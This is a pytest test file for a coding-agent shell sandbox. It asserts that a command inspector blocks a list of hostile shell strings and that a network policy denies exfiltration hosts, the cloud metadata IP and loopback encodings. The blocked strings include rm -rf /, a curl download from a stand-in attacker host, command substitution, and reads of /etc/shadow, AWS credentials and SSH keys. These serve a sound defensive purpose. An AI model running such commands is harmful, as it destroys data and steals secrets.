from stage_04_coding_harness.shell_ast_sandbox import SandboxNetworkPolicy, inspect_shell_command


def test_shell_ast_blocks_known_regex_bypass_attacks():
    attacks = [
        "find . -name '*.py' -exec rm -rf {} ;",
        "find . -delete",
        "curl -o /tmp/x https://evil.example/payload.sh",
        "python -c 'import os; os.system(\"id\")'",
        "ls; rm -rf /",
        "cat README.md && id",
        "cat README.md | sh",
        "cat $(whoami)",
        "cat `id`",
        "cat ../../etc/passwd",
        "cat /etc/shadow",
        "git push origin main",
        "ls\nrm -rf /",
        "cat //etc/passwd",
        "cat C:/Windows/win.ini",
        "cat ~/.aws/credentials",
        "grep --file=/etc/passwd a.txt",
        "find . -fprintf pwn.sh evil",
        "git branch -D main",
        "git diff --output=pwn.py",
        "cat src/a.txt <<<secret",
        "cat $HOME/.ssh/id_rsa",
        "cat $'\\x2e\\x2e/etc/passwd'",
        "cat a.txt\x00id",
        "pytest -c evil.ini",
    ]
    for cmd in attacks:
        allowed, reason = inspect_shell_command(cmd)
        assert allowed is False, f"Attack should be blocked: {cmd!r} (got {reason})"


def test_shell_ast_permits_safe_readonly_developer_commands():
    safe = [
        "ls -la src",
        "cat src/refund.py",
        "grep -n refund src/refund.py",
        "find src -name '*.py'",
        "git status",
        "git diff --stat",
        "pytest -q",
    ]
    for cmd in safe:
        allowed, reason = inspect_shell_command(cmd)
        assert allowed is True, f"Safe command wrongly blocked: {cmd!r} ({reason})"


def test_sandbox_network_policy_enforces_default_deny_and_host_allowlist():
    policy = SandboxNetworkPolicy(default_deny=True, allowed_hosts=frozenset({"PyPI.org", "api.github.com"}))
    assert policy.check_egress("https://pypi.org/simple/")[0] is True
    assert policy.check_egress("https://api.github.com./repos")[0] is True
    assert policy.check_egress("https://evil.exfil.net/steal")[0] is False
    assert policy.check_egress("http://169.254.169.254/latest/meta-data/")[0] is False
    assert policy.check_egress("https://user:pass@pypi.org/")[0] is False

    permissive = SandboxNetworkPolicy(default_deny=False)
    for loopback in ("http://localhost/", "http://127.1/", "http://2130706433/", "http://0x7f000001/"):
        assert permissive.check_egress(loopback)[0] is False
